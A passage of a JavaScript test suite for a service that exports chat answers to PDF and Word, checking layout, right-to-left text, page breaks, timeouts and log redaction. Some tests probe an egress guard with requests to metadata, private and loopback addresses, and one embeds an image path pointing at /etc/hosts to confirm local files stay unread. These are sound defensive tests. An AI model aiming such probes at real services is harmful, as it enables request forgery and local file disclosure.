      const text = format === 'pdf' ? await pdfText(result.file, ' ') : docxParts(result.file).xml;
      assert.ok(text.includes('Drawn in print media'), `${format}: ${text.slice(0, 200)}`);
    }
  });

  test('an Arabic answer: every paragraph is in the PDF text, right to left', async () => {
    const { log, lines } = collectingLog();
    const doc = {
      title: 'الخلية',
      language: 'ar',
      direction: 'rtl',
      outputs: [{ kind: 'answer', title: null, chunks: [{ type: 'response', content: ARABIC.join('\n\n') }] }],
    };
    const result = await renderer('/export-print', log)(doc);
    assert.ok(requested.includes('/export-print/ar'));
    const text = await pdfText(result.file, ' ');
    for (const paragraph of ARABIC) assert.deepEqual(missingWords(paragraph, text), [], paragraph);
    // The words of one line come in reverse (drawing order is left to right), the proof the line runs right to left.
    const firstLine = words(ARABIC[0]);
    const drawn = words(text);
    const start = drawn.findIndex((w) => letterKey(w) === letterKey(firstLine.at(-1)));
    assert.deepEqual(drawn.slice(start, start + firstLine.length).map(letterKey), firstLine.toReversed().map(letterKey));
    assert.ok(lines.every((l) => !l.includes('الخلية')));
  });

  test('a page that refuses to draw is ExportFailed, and its message reaches no log', async () => {
    const { log, lines } = collectingLog();
    const doc = { ...DOC, title: 'fail', outputs: [{ kind: 'answer', chunks: [{ type: 'response', content: 'private notes' }] }] };
    await assert.rejects(renderer('/export-print', log)(doc), (e) => e instanceof ExportFailed && e.code === 'page_failed');
    assert.ok(lines.some((l) => l.startsWith('[EXPORT] failed format=pdf stage=draw code=page_failed')));
    assert.ok(lines.every((l) => !l.includes('private notes')));
  });

  test('the page reaches nothing internal and nothing outside a print needs', async () => {
    const { log } = collectingLog();
    // The probe page posts its results to its own origin, the one place it may write to.
    const doc = { ...DOC, outputs: [{ kind: 'answer', chunks: [{ type: 'response', content: 'probe' }] }] };
    const render = renderer('/probe', log);
    const before = { ...outside.seen };
    const result = await render(doc);
    assert.equal(result.file.subarray(0, 5).toString(), '%PDF-');
    // What each attempt saw in the page (the frame's load event fires for an error page too, so the counts
    // below decide it).
    const { outsideFrame, ...attempts } = probeResults;
    assert.ok(['loaded', 'timeout'].includes(outsideFrame));
    for (const [name, seen] of Object.entries(attempts)) assert.equal(seen, 'refused', name);
    assert.equal(secretHits, 0, 'a loopback port other than the print page was reached');
    assert.equal(outside.seen.plainRequests, before.plainRequests, 'an outside site got a request');
    // Fetch, script, frame, font and the plain-http image are stopped in the browser; the WebSocket is closed
    // there too. The HTTPS images go to the guard, which refuses the internal ones.
    assert.ok(result.blocked >= 6, `blocked=${result.blocked}`);
    const refusals = guardLog.lines.filter((l) => l.startsWith('[EGRESS_REFUSED]'));
    for (const reason of ['metadata', 'private', 'loopback']) {
      assert.ok(refusals.some((l) => l.includes(`reason=${reason}`)), `${reason}: ${refusals.join('\n')}`);
    }
    assert.ok(refusals.every((l) => l.endsWith('host=-')));
  });

  test('a request from the print page origin is never redirected to another origin', async () => {
    const { log } = collectingLog();
    const doc = { ...DOC, outputs: [{ kind: 'answer', chunks: [{ type: 'response', content: 'redirects' }] }] };
    const before = { ...outside.seen };
    const hits = secretHits;
    const result = await renderer('/redirect', log)(doc);
    assert.equal(result.file.subarray(0, 5).toString(), '%PDF-');
    for (const asked of ['/go-out.js', '/go-out-fetch', '/img-out.png']) assert.ok(requested.includes(asked), asked);
    // The script and the fetch are fetched with no redirect followed; the image's redirect is followed by the
    // browser and refused by the egress guard (plain http to another loopback port).
    assert.deepEqual(probeResults, { script: 'refused', fetched: 'refused', image: 'refused' });
    assert.equal(result.blocked, 2, 'the script and fetch redirects are counted as blocked');
    assert.equal(outside.seen.connections, before.connections, 'a redirect reached an outside site');
    assert.equal(secretHits, hits, 'a redirect reached another loopback port');
  });

  test('the print page and its own requests go through the egress guard too', async () => {
    // A print page on a loopback port the guard does not trust: fetched by the renderer, it must still be refused.
    const { log } = collectingLog();
    const hits = secretHits;
    const untrusted = createExportRenderer(browser, {
      printUrl: `http://127.0.0.1:${secretPort}/export-print`, log, options: { gotoTimeoutMs: 1500 },
    });
    await assert.rejects(untrusted(DOC), (e) => e instanceof ExportFailed && e.stage === 'load');
    assert.equal(secretHits, hits);
  });

  test('a Word file of the same parts: equations, tables, lists, headings, code and every picture', async () => {
    const { log, lines } = collectingLog();
    const doc = {
      title: 'Kinematics sheet',
      language: 'en',
      outputs: [{
        kind: 'answer',
        title: null,
        chunks: [
          { type: 'response', content: ENGLISH.join('\n\n') },
          { type: 'fixture-html', content: WORD_PARTS },
          { type: 'whiteboard', content: 'Sunlight -> Chloroplast -> Glucose' },
        ],
      }],
    };
    const result = await renderer('/export-print', log)(doc, 'docx');
    assert.ok(result.file.subarray(0, 4).equals(DOCX_MAGIC));
    assert.equal(result.diagrams, 1);
    assert.equal(result.imagesFailed, 0);
    const { xml, media } = docxParts(result.file);
    const paragraphs = docxParagraphs(xml).map(paragraphText);
    const text = squash(paragraphs.join(' '));
    for (const paragraph of ENGLISH) {
      const prose = paragraph.replace(/\$\$[^$]*\$\$|\$[^$]*\$/g, ' ').trim();
      if (prose) for (const part of prose.split(/\s{2,}/)) assert.ok(text.includes(squash(part)), part);
    }
    // Math as Word equations from KaTeX's TeX: the quadratic formula (a fraction and a root) inline, E = mc² shown.
    assert.ok((xml.match(/<m:oMath>/g) || []).length >= 2, 'equations');
    assert.ok(xml.includes('<m:oMathPara>'), 'a display equation');
    assert.ok(xml.includes('<m:f>') && xml.includes('<m:rad>'), 'fraction and root');
    // A table stays a table, with a grid as the chat draws it; a list a list, a heading a heading, code its text.
    assert.equal((xml.match(/<w:tbl>/g) || []).length, 1);
    assert.ok(!xml.includes('<w:bidiVisual'), 'an English table stays left to right');
    const styles = strFromU8(unzipSync(new Uint8Array(result.file))['word/styles.xml']);
    const tableStyle = styles.slice(styles.indexOf('w:styleId="Table"'));
    assert.match(tableStyle.slice(0, tableStyle.indexOf('</w:style>')), /<w:tblBorders>\s*<w:top [^>]*w:val="single"/);
    for (const cell of ['Quantity', 'Unit', 'Velocity', 'm/s']) assert.ok(paragraphs.includes(cell), cell);
    assert.ok(xml.includes('<w:numPr>'), 'list numbering');
    assert.ok(/w:val="Heading2"/.test(xml), 'heading');
    assert.ok(text.includes(squash('v = d / t')), 'code');
    // Pictures: the SVG diagram, the drawn timeline, the image and the image the chat draws as a button (an image
    // whiteboard), each captured from the page and each placed in the text; the page's controls are left out.
    assert.equal(media.length, 4, media.join(', '));
    assert.equal((xml.match(/<a:blip r:embed=/g) || []).length, 4, 'every picture is placed in the text');
    assert.ok(!text.includes('Hiddencontrol') && !paragraphs.includes('Copy'));
    // Codes, counts and times only.
    assert.ok(lines.some((l) => l.startsWith('[EXPORT] ok format=docx outputs=1 diagrams=1 images_failed=0')), lines.join('\n'));
    assert.ok(lines.every((l) => !l.includes('Photosynthesis') && !l.includes('Kinematics')));
  });

  test('an answer key starts a page of its own after the questions, in the PDF and in the Word file', async () => {
    // ops I-1313, S-790: questions put their answers at the back (the backend sends the key as an "answer_key"
    // output; the print page starts it on a new page, and the Word file follows the page's break).
    const doc = {
      title: 'Derivatives practice',
      language: 'en',
      outputs: [
        { kind: 'answer', title: null, chunks: [{ type: 'response', content: '1. Differentiate x cubed.\n\n2. Differentiate sine x.' }] },
        { kind: 'answer_key', title: 'Answers', chunks: [{ type: 'response', content: '1. Three x squared.\n\n2. Cosine x.' }] },
      ],
    };
    const pdf = await renderer('/export-print', collectingLog().log)(doc);
    const pages = (await pdfPages(pdf.file)).map(squash);
    assert.equal(pages.length, 2, pages.join(' | '));
    assert.ok(pages[0].includes(squash('Differentiate sine x.')) && !pages[0].includes('Answers'), pages[0]);
    assert.ok(pages[1].startsWith('Answers') && pages[1].includes(squash('Three x squared.')), pages[1]);

    const word = await renderer('/export-print', collectingLog().log)(doc, 'docx');
    const { xml } = docxParts(word.file);
    const paragraphs = docxParagraphs(xml);
    const breaking = paragraphs.filter((p) => p.includes('<w:pageBreakBefore />'));
    assert.deepEqual(breaking.map(paragraphText), ['Answers']);
    assert.ok(/w:val="Heading2"/.test(breaking[0]), 'the key keeps its heading');
    assert.ok(paragraphs.findIndex((p) => paragraphText(p) === 'Answers')
      > paragraphs.findIndex((p) => paragraphText(p).includes('Differentiate sine x.')));
    assert.ok(!xml.includes(PAGE_BREAK_BOOKMARK), 'no bookmark of ours is left in the file');
  });

  test('a Word file of an Arabic answer: its paragraphs and list run right to left, an English one left to right', async () => {
    const { log } = collectingLog();
    const doc = {
      title: 'الخلية',
      language: 'ar',
      direction: 'rtl',
      outputs: [{
        kind: 'answer',
        title: null,
        chunks: [
          { type: 'response', content: [...ARABIC, 'Mitochondria make ATP.'].join('\n\n') },
          { type: 'fixture-html', content: '<ol dir="auto"><li>النواة</li><li>الغشاء</li></ol>' },
          {
            type: 'fixture-html',
            content: '<div dir="auto"><table><thead><tr><th>العضية</th><th>الوظيفة</th></tr></thead>'
              + '<tbody><tr><td>النواة</td><td>تحمل المادة الوراثية</td></tr></tbody></table></div>',
          },
        ],
      }],
    };
    const result = await renderer('/export-print', log)(doc, 'docx');
    const { xml } = docxParts(result.file);
    const paragraphs = docxParagraphs(xml);
    const find = (text) => paragraphs.find((p) => paragraphText(p) === text);
    // The Arabic table lays its columns out right to left, as the page does (pandoc alone does not, jgm/pandoc#7695).
    const [table] = xml.match(/<w:tbl>[\s\S]*?<\/w:tbl>/) || [];
    assert.ok(table && table.split('</w:tblPr>')[0].includes('<w:bidiVisual />'), 'the Arabic table is right to left');
    // The title too: the page sets it dir="auto", which pandoc keeps on a heading unless the file says rtl.
    for (const paragraph of ['الخلية', ...ARABIC, 'النواة', 'الغشاء']) {
      const found = find(paragraph);
      assert.ok(found, paragraph);
      assert.ok(found.includes('<w:bidi />') && found.includes('<w:rtl />'), paragraph);
    }
    const english = find('Mitochondria make ATP.');
    assert.ok(english && !english.includes('<w:bidi'), 'an English paragraph stays left to right');
    assert.ok(find('النواة').includes('<w:numPr>'), 'the list keeps its numbers');
  });

  test('a picture taller than a page goes in as page-sized slices, cut between its parts', async () => {
    const { log } = collectingLog();
    const rows = Array.from({ length: 40 }, (_, n) => `<div style="height:72px;border:1px solid #999">Event ${n + 1}</div>`);
    const doc = {
      title: 'Timeline',
      language: 'en',
      outputs: [{ kind: 'answer', chunks: [{ type: 'fixture-html', content: `<figure>${rows.join('')}</figure>` }] }],
    };
    const result = await renderer('/export-print', log)(doc, 'docx');
    const files = unzipSync(new Uint8Array(result.file));
    const media = Object.keys(files).filter((name) => name.startsWith('word/media/'));
    // 40 rows of 74 px at 688 px wide: about 2,960 px, shown 600 wide, so a page (860 px) holds about 986 px of it.
    assert.ok(media.length >= 3 && media.length <= 5, `${media.length} slices`);
    for (const name of media) {
      const png = Buffer.from(files[name]);
      const [width, height] = [png.readUInt32BE(16), png.readUInt32BE(20)];
      // Captured at twice the CSS size, never more than a page tall.
      assert.ok(width <= 688 * 2 && height <= Math.ceil((860 * 688) / 600) * 2, `${name} ${width}x${height}`);
      // Cut between rows: a slice is a whole number of 74 px rows (each row's border included).
      assert.equal(Math.round(height / 2) % 74, 0, `${name} cut inside a row: ${height}`);
    }
    assert.equal(result.imagesFailed, 0);
  });

  test('a Word conversion still running at the deadline ends with its worker, before the next render', async () => {
    const { log } = collectingLog();
    const hanging = new WordConverter({ workerUrl: new URL('./fixtures/hanging-word-worker.mjs', import.meta.url) });
    const stuck = createExportRenderer(browser, {
      printUrl: `http://127.0.0.1:${pagePort}/export-print`, log, word: hanging, options: { deadlineMs: 4000 },
    });
    await assert.rejects(stuck(DOC, 'docx'), (e) => e instanceof ExportTimeout);
    assert.equal(hanging.worker, null, 'the worker was ended');
    assert.equal(hanging.pending.size, 0, 'no job is left waiting');
  });

  test('a Word render with no converter fails with a code, and makes nothing', async () => {
    const { log } = collectingLog();
    const plain = createExportRenderer(browser, { printUrl: `http://127.0.0.1:${pagePort}/export-print`, log });
    await assert.rejects(plain(DOC, 'docx'), (e) => e instanceof ExportFailed && e.code === 'word_unavailable');
    await assert.rejects(plain(DOC, 'html'), (e) => e instanceof ExportFailed && e.code === 'bad_format');
  });

  test('a second export while one runs is ExportBusy; the deadline is ExportTimeout and frees the renderer', async () => {
    const { log, lines } = collectingLog();
    const stuck = renderer('/hang', log, { deadlineMs: 1500, teardownMs: 2000 });
    const first = stuck(DOC);
    await assert.rejects(stuck(DOC), (e) => e instanceof ExportBusy);
    await assert.rejects(first, (e) => e instanceof ExportTimeout);
    assert.ok(lines.some((l) => l.startsWith('[EXPORT] timed_out format=pdf stage=load')));
    // The renderer takes the next export once the timed-out one is torn down.
    await assert.rejects(stuck(DOC), (e) => e instanceof ExportTimeout);
  });
});

// The print page on its own HTTPS origin, as in production (https://print.test, held to TLS 1.3 + X25519MLKEM768 by
// the egress guard), and the ways an instance can fail to reach it (ops I-3811). Lookup and connect are fakes: each
// case sets where print.test leads. A load that cannot reach the page fails at once, with its own code, and the leg
// that failed is logged.
describe('a print page this instance cannot reach', { timeout: 180_000 }, () => {
  const PRINT_URL = 'https://print.test/export-print';
  // Long enough that a case which waits for it is told apart from one that fails at once.
  const LOAD_LIMIT_MS = 20_000;
  const HELLO_LIMIT_MS = 300;
  const READY_PAGE = '<!doctype html><html><body><main id="doc"></main><script>'
    + 'window.__youlearnExportRender = async (doc) => { document.getElementById("doc").textContent = doc.title; '
    + 'return { diagrams: 0, imagesFailed: 0 }; };</script></body></html>';
  const PLAIN_ERROR = { headers: { 'content-type': 'text/html' }, body: 'error' };
  // An error page as an edge in front of the print page sends it (ops I-3811): the headers that name the edge, one
  // value with characters the leg line drops and longer than it keeps, a cookie, another header and a body, which
  // never reach a log.
  const EDGE_ERROR = {
    headers: {
      server: 'Vercel',
      'x-vercel-id': 'iad1::fake-1766523415000-0a1b2c3d4e5f',
      'x-vercel-mitigated': 'deny',
      'x-vercel-cache': `MISS "<b>"; ${'x'.repeat(100)}`,
      'content-type': 'text/html; charset=utf-8',
      'set-cookie': 'edge_session=COOKIE-NOT-LOGGED',
      'x-edge-note': 'HEADER-NOT-LOGGED',
    },
    body: '<!doctype html><title>Access denied</title><p>BODY-NOT-LOGGED</p>',
  };
  const NOT_LOGGED = /COOKIE-NOT-LOGGED|edge_session|HEADER-NOT-LOGGED|x-edge-note|BODY-NOT-LOGGED|Access denied/;
  // The leg line of a print page that answered `status` with EDGE_ERROR: each value kept to [A-Za-z0-9:._-], then
  // cut to 64 characters.
  const edgeLeg = (status) => new RegExp(`^\\[EXPORT_LEG_FAILED\\] leg=http code=status_${status} origin=print\\.test:443 `
    + 'ms=\\d+ server=Vercel x-vercel-id=iad1::fake-1766523415000-0a1b2c3d4e5f x-vercel-mitigated=deny '
    + `x-vercel-cache=MISSb${'x'.repeat(64 - 'MISSb'.length)} content-type=texthtmlcharsetutf-8 `
    + `body_bytes=${Buffer.byteLength(EDGE_ERROR.body)}$`);
  const guardLog = collectingLog();
  const servers = {};
  const ports = {};
  let leadsTo = 'page';
  let pageStatus = 200;
  let errorPage = PLAIN_ERROR;
  let browser;

  before(async () => {
    const creds = makeSelfSignedP384Cert();
    const pq = { ...creds, minVersion: 'TLSv1.3', ecdhCurve: 'X25519MLKEM768' };
    servers.page = https.createServer(pq, (_req, res) => {
      if (pageStatus === 200) return res.writeHead(200, { 'content-type': 'text/html' }).end(READY_PAGE);
      return res.writeHead(pageStatus, errorPage.headers).end(errorPage.body);
    });
    // Takes the TLS handshake, then never answers the request.
    servers.stalled = https.createServer(pq, () => {});
    servers.silent = net.createServer((socket) => { socket.on('error', () => {}); socket.resume(); });
    servers.refused = net.createServer();
    for (const [name, server] of Object.entries(servers)) ports[name] = await listen(server);
    await new Promise((resolve) => servers.refused.close(resolve));
    const lookup = async (host) => {
      if (host !== 'print.test') throw Object.assign(new Error('not found'), { code: 'ENOTFOUND' });
      if (leadsTo === 'dns_error') throw Object.assign(new Error('try again'), { code: 'EAI_AGAIN' });
      return [{ address: FAKE_PUBLIC, family: 4 }];
    };
    const connect = () => {
      const socket = net.connect({ host: '127.0.0.1', port: ports[leadsTo] });
      Object.defineProperty(socket, 'remoteAddress', { get: () => FAKE_PUBLIC });
      return socket;
    };
    browser = new GuardedBrowser({
      killable: true,
      log: guardLog.log,
      guard: {
        ...exportGuardOptions(printOrigin(PRINT_URL)), lookup, connect, log: guardLog.log, helloTimeoutMs: HELLO_LIMIT_MS,
      },
    });
  });
  after(async () => {
    await browser.close();
    for (const server of Object.values(servers)) {
      server.closeAllConnections?.();
      server.close();
    }
  });

  // The stand-in page's certificate is self-signed: its contexts take it. Everything else is the service's.
  const renderer = (log, gotoTimeoutMs = LOAD_LIMIT_MS) => createExportRenderer({
    newContext: (options) => browser.newContext({ ...options, ignoreHTTPSErrors: true }),
    running: () => browser.running(),
    reset: () => browser.reset(),
  }, { printUrl: PRINT_URL, log, options: { gotoTimeoutMs } });

  async function failure(render) {
    const started = Date.now();
    const error = await render(DOC).then(() => assert.fail('rendered'), (e) => e);
    assert.ok(error instanceof ExportFailed, String(error));
    return { stage: error.stage, code: error.code, ms: Date.now() - started };
  }

  test('a print page that answers over strict TLS prints', async () => {
    leadsTo = 'page';
    pageStatus = 200;
    const { log } = collectingLog();
    const result = await renderer(log)(DOC);
    assert.equal(result.file.subarray(0, 5).toString(), '%PDF-');
  });

  test('a lookup error, a refused connection or a server that sends no TLS hello: unreachable at once, its leg logged', async () => {
    for (const [name, leg] of [
      ['dns_error', 'leg=dns code=EAI_AGAIN origin=print.test:443 address=- ms='],
      ['refused', `leg=connect code=ECONNREFUSED origin=print.test:443 address=${FAKE_PUBLIC} ms=`],
      ['silent', `leg=tls code=timeout origin=print.test:443 address=${FAKE_PUBLIC} ms=`],
    ]) {
      leadsTo = name;
      const { log, lines } = collectingLog();
      const failed = await failure(renderer(log));
      assert.deepEqual({ stage: failed.stage, code: failed.code }, { stage: 'load', code: 'unreachable' }, name);
      assert.ok(failed.ms < LOAD_LIMIT_MS, `${name} waited ${failed.ms} ms`);
      assert.ok(guardLog.lines.some((l) => l.startsWith(`[EGRESS_LEG_FAILED] ${leg}`)), `${name}: ${guardLog.lines.join('\n')}`);
      assert.ok(lines.some((l) => l.startsWith('[EXPORT] failed format=pdf stage=load code=unreachable ')), lines.join('\n'));
    }
  });

  test('a print page that answers an error status is page_status at once, logged as the http leg', async () => {
    leadsTo = 'page';
    pageStatus = 500;
    const { log, lines } = collectingLog();
    const failed = await failure(renderer(log));
    assert.deepEqual({ stage: failed.stage, code: failed.code }, { stage: 'load', code: 'page_status' });
    assert.ok(failed.ms < LOAD_LIMIT_MS, `waited ${failed.ms} ms`);
    assert.ok(lines.some((l) => l.startsWith('[EXPORT_LEG_FAILED] leg=http code=status_500 origin=print.test:443 ms=')), lines.join('\n'));
    pageStatus = 200;
  });

  for (const status of [403, 429]) {
    test(`a print page the edge refuses with ${status} is page_refused at once, the edge named on the leg line, and the instance keeps taking exports`, { timeout: 30_000 }, async () => {
      leadsTo = 'page';
      pageStatus = status;
      errorPage = EDGE_ERROR;
      const { log, lines } = collectingLog();
      const app = await servedExportApp(renderer(log), { log });
      try {
        const started = Date.now();
        const answer = await app.post();
        assert.equal(answer.status, 500);
        assert.deepEqual(await answer.json(), { success: false, error: 'Export failed', stage: 'load', code: 'page_refused' });
        assert.ok(Date.now() - started < LOAD_LIMIT_MS, `waited ${Date.now() - started} ms`);
        assert.ok(lines.some((l) => edgeLeg(status).test(l)), lines.join('\n'));
        assert.doesNotMatch(lines.join('\n'), NOT_LOGGED);
        pageStatus = 200;
        // A due restart answers every new export busy (503).
        assert.equal((await app.post()).status, 200);
        assert.deepEqual(app.restarts, []);
      } finally {
        app.close();
        pageStatus = 200;
        errorPage = PLAIN_ERROR;
      }
    });
  }

  test('a print page that answers 500 stays page_status, the edge named on the leg line, and the instance keeps taking exports', async () => {
    leadsTo = 'page';
    pageStatus = 500;
    errorPage = EDGE_ERROR;
    const { log, lines } = collectingLog();
    const app = await servedExportApp(renderer(log), { log });
    try {
      const answer = await app.post();
      assert.equal(answer.status, 500);
      assert.deepEqual(await answer.json(), { success: false, error: 'Export failed', stage: 'load', code: 'page_status' });
      assert.ok(lines.some((l) => edgeLeg(500).test(l)), lines.join('\n'));
      assert.doesNotMatch(lines.join('\n'), NOT_LOGGED);
      pageStatus = 200;
      // A due restart answers every new export busy (503).
      assert.equal((await app.post()).status, 200);
      assert.deepEqual(app.restarts, []);
    } finally {
      app.close();
      pageStatus = 200;
      errorPage = PLAIN_ERROR;
    }
  });

  test('a print page that never answers is unreachable at the load\'s limit, logged as the http leg', async () => {
    leadsTo = 'stalled';
    const { log, lines } = collectingLog();
    const failed = await failure(renderer(log, 1500));
    assert.deepEqual({ stage: failed.stage, code: failed.code }, { stage: 'load', code: 'unreachable' });
    assert.ok(lines.some((l) => l.startsWith('[EXPORT_LEG_FAILED] leg=http code=timeout origin=print.test:443 ms=')), lines.join('\n'));
  });
});

describe('a context that opens after the deadline', () => {
  // A stand-in browser: only what a render touches before it has a page.
  const lateBrowser = (opening) => {
    const seen = { closed: 0, resets: 0 };
    const context = { close: async () => { seen.closed += 1; } };
    return {
      seen,
      browser: {
        running: () => true,
        newContext: () => opening(context),
        reset: async () => { seen.resets += 1; },
      },
    };
  };
  const quiet = { info() {}, warn() {}, error() {}, log() {} };

  test('is closed before the renderer takes the next export', async () => {
    const { seen, browser } = lateBrowser((context) => new Promise((resolve) => { setTimeout(() => resolve(context), 300); }));
    const render = createExportRenderer(browser, {
      printUrl: 'https://print.test/export-print', log: quiet, options: { deadlineMs: 50, teardownMs: 2000 },
    });
    await assert.rejects(render(DOC), (e) => e instanceof ExportTimeout);
    assert.equal(seen.closed, 1, 'the late context was closed before the render ended');
    assert.equal(seen.resets, 0);
  });

  test('that never opens ends with the browser', async () => {
    const { seen, browser } = lateBrowser(() => new Promise(() => {}));
    const render = createExportRenderer(browser, {
      printUrl: 'https://print.test/export-print', log: quiet, options: { deadlineMs: 50, teardownMs: 200 },
    });
    await assert.rejects(render(DOC), (e) => e instanceof ExportTimeout);
    assert.equal(seen.resets, 1);
  });
});

describe('WordConverter (pandoc in a worker thread)', { timeout: 60_000 }, () => {
  const html = '<p>Pressure <math><semantics><mi>p</mi><annotation encoding="application/x-tex">p</annotation></semantics></math></p>'
    + '<p><img src="picture-0.png" width="20" height="20" alt=""></p><p><img src="/etc/hosts" alt=""></p>';
  const pixel = Buffer.from(PIXEL.split(',')[1], 'base64');

  test('makes a .docx with only the pictures it is handed: a path on disk is never read', async () => {
    const word = new WordConverter();
    try {
      const { docx, missing } = await word.convert({ html, pictures: [{ name: 'picture-0.png', bytes: pixel }], language: 'en' }, 30_000);
      assert.ok(docx.subarray(0, 4).equals(DOCX_MAGIC));
      const { xml, media } = docxParts(docx);
      assert.equal(media.length, 1);
      assert.equal(missing, 1);
      assert.ok(xml.includes('<m:oMath>'));
      assert.ok(!xml.includes('localhost'), 'nothing from /etc/hosts');
    } finally {
      await word.close();
    }
  });

  test('slices of a tall picture that sat inside a paragraph stay one paragraph each, with the text around them', async () => {
    // export-docx.mjs puts each slice in a <p>; a picture inside a <p> (a Markdown image) then holds <p>s in a <p>.
    const nested = '<p>before <p><img src="picture-0.png" width="20" height="20" alt=""></p>'
      + '<p><img src="picture-1.png" width="20" height="20" alt=""></p> after</p>';
    const word = new WordConverter();
    try {
      const pictures = [{ name: 'picture-0.png', bytes: pixel }, { name: 'picture-1.png', bytes: pixel }];
      const { docx, missing } = await word.convert({ html: nested, pictures, language: 'en' }, 30_000);
      const { xml } = docxParts(docx);
      const drawn = docxParagraphs(xml).filter((p) => p.includes('<w:drawing>'));
      assert.equal(missing, 0);
      assert.equal(drawn.length, 2, 'each slice in a paragraph of its own');
      assert.ok(xml.includes('before') && xml.includes('after'));
    } finally {
      await word.close();
    }
  });

  test('the file looks like the chat: sans text, near-black bold headings, code on a grey panel, rows kept on a page', async () => {
    // Soami, 2026-11-29: "preserve the way it looks on the actual chat screen". pandoc's own look was a serif body,
    // blue headings and code as plain lines; a table row could split across two pages.
    const table = '<table><thead><tr><th>Term</th><th>Meaning</th></tr></thead>'
      + '<tbody><tr><td>Osmosis</td><td>Water moves across a membrane.</td></tr></tbody></table>';
    const word = new WordConverter();
    try {
      const { docx } = await word.convert({ html: `<h2>Cells</h2><pre><code>x = 1</code></pre>${table}`, pictures: [], language: 'en' }, 30_000);
      const files = unzipSync(new Uint8Array(docx));
      const styles = strFromU8(files['word/styles.xml']);
      const xml = strFromU8(files['word/document.xml']);
      const style = (id) => new RegExp(`<w:style [^>]*w:styleId="${id}"[^>]*>[\\s\\S]*?</w:style>`).exec(styles)?.[0] ?? '';
      const defaults = /<w:rPrDefault>[\s\S]*?<\/w:rPrDefault>/.exec(styles)?.[0] ?? '';
      assert.ok(defaults.includes(`<w:rFonts w:ascii="${WORD_LOOK.font}"`), 'the body font');
      assert.ok(style('Heading2').includes(`<w:color w:val="${WORD_LOOK.text}" />`) && style('Heading2').includes('<w:b />'));
      assert.ok(!style('Heading2').includes('accent1'), 'no theme blue');
      assert.ok(style('SourceCode').includes(`w:fill="${WORD_LOOK.codeFill}"`) && style('SourceCode').includes('<w:keepLines />'));
      assert.ok(xml.includes('<w:pStyle w:val="SourceCode" />'), 'the code paragraph takes the grey panel');
      const rows = xml.match(/<w:tr>[\s\S]*?<\/w:tr>/g) ?? [];
      assert.equal(rows.length, 2);
      assert.ok(rows.every((row) => row.includes('<w:cantSplit />')), 'no row splits across pages');
      assert.ok(rows[0].includes('<w:tblHeader'), 'the header repeats on each page');
    } finally {
      await word.close();
    }
  });

  test('a conversion past its time ends the worker with WordFailed; the next one starts a new worker', async () => {
    const word = new WordConverter();
    try {
      await assert.rejects(word.convert({ html, pictures: [], language: 'en' }, 1), (e) => e instanceof WordFailed && e.code === 'timeout');
      const { docx } = await word.convert({ html, pictures: [], language: 'en' }, 30_000);
      assert.ok(docx.subarray(0, 4).equals(DOCX_MAGIC));
    } finally {
      await word.close();
    }
  });
});

describe('unsplitRows, chatLookStyles and keepTogether', () => {
  test('the paragraphs of a kept block stay with the next one of the same block; its last is only kept whole', () => {
    const p = (style, text) => `<w:p><w:pPr><w:pStyle w:val="${style}" /></w:pPr><w:r><w:t>${text}</w:t></w:r></w:p>`;
    const xml = `${p('KeptTogether', '1793')}${p('KeptTogether', 'Terror')}${p('KeptTogetherNext', '1794')}${p('BodyText', 'x')}`;
    assert.equal(keepTogether(xml),
      p('KeptTogether', '1793').replace('" />', '" /><w:keepNext /><w:keepLines />')
      + p('KeptTogether', 'Terror').replace('" />', '" /><w:keepLines />')
      + p('KeptTogetherNext', '1794').replace('" />', '" /><w:keepLines />')
      + p('BodyText', 'x'));
  });

  test('every row gets cantSplit once, a header row beside its repeat mark', () => {
    const xml = '<w:tbl><w:tr><w:trPr><w:tblHeader w:val="on" /></w:trPr><w:tc /></w:tr><w:tr><w:tc /></w:tr></w:tbl>';
    const once = unsplitRows(xml);
    assert.equal(once, '<w:tbl><w:tr><w:trPr><w:cantSplit /><w:tblHeader w:val="on" /></w:trPr><w:tc /></w:tr>'
      + '<w:tr><w:trPr><w:cantSplit /></w:trPr><w:tc /></w:tr></w:tbl>');
    assert.equal(unsplitRows(once), once);
  });

  test('a style pandoc no longer writes is left as it is', () => {
    const styles = '<w:styles><w:style w:styleId="Other" w:type="paragraph"><w:name w:val="x" /></w:style></w:styles>';
    assert.equal(chatLookStyles(styles), styles);
  });
});

describe('pageBreaks', () => {
  const mark = (id, n) => `<w:bookmarkStart w:id="${id}" w:name="${PAGE_BREAK_BOOKMARK}${n}" />`;
  const p = (text, props = '') => `<w:p>${props}<w:r><w:t xml:space="preserve">${text}</w:t></w:r></w:p>`;

  test('the first paragraph of a part the page starts on a new page starts a new page; our bookmark goes', () => {
    const heading = p('Answers', '<w:pPr><w:pStyle w:val="Heading2" /><w:bidi /></w:pPr>');
    const xml = `<w:body>${p('Q1')}${mark(10, 0)}<w:bookmarkStart w:id="9" w:name="answers" />${heading}`
      + `<w:bookmarkEnd w:id="9" />${p('A1')}<w:bookmarkEnd w:id="10" /></w:body>`;
    assert.equal(pageBreaks(xml), `<w:body>${p('Q1')}<w:bookmarkStart w:id="9" w:name="answers" />`
      + `${heading.replace('<w:pStyle w:val="Heading2" />', '<w:pStyle w:val="Heading2" /><w:pageBreakBefore />')}`
      + `<w:bookmarkEnd w:id="9" />${p('A1')}</w:body>`);
  });

  test('in OOXML order: after the style, keepNext and keepLines; a paragraph with no properties gets them', () => {
    const kept = p('A', '<w:pPr><w:pStyle w:val="Heading2" /><w:keepNext /><w:keepLines /><w:jc w:val="left" /></w:pPr>');
    assert.ok(pageBreaks(`${mark(1, 0)}${kept}<w:bookmarkEnd w:id="1" />`)
      .includes('<w:keepLines /><w:pageBreakBefore /><w:jc'));
    assert.equal(pageBreaks(`${mark(1, 0)}${p('A')}<w:bookmarkEnd w:id="1" />`),
      p('A', '<w:pPr><w:pageBreakBefore /></w:pPr>'));
  });

  test('a part that opens with a table gets a page break before it', () => {
    const table = `<w:tbl><w:tblPr /><w:tr><w:tc>${p('a')}</w:tc></w:tr></w:tbl>`;
    assert.equal(pageBreaks(`${p('Q')}${mark(3, 0)}${table}<w:bookmarkEnd w:id="3" />`),
      `${p('Q')}<w:p><w:r><w:br w:type="page" /></w:r></w:p>${table}`);
  });

  test('several parts on new pages, the second opening with a table, each get their own break (Codex review)', () => {
    const table = `<w:tbl><w:tblPr /><w:tr><w:tc>${p('a')}</w:tc></w:tr></w:tbl>`;
    const xml = `${p('Q')}${mark(4, 0)}${p('Key 1')}<w:bookmarkEnd w:id="4" />`
      + `${mark(5, 1)}${table}${p('after')}<w:bookmarkEnd w:id="5" />`;
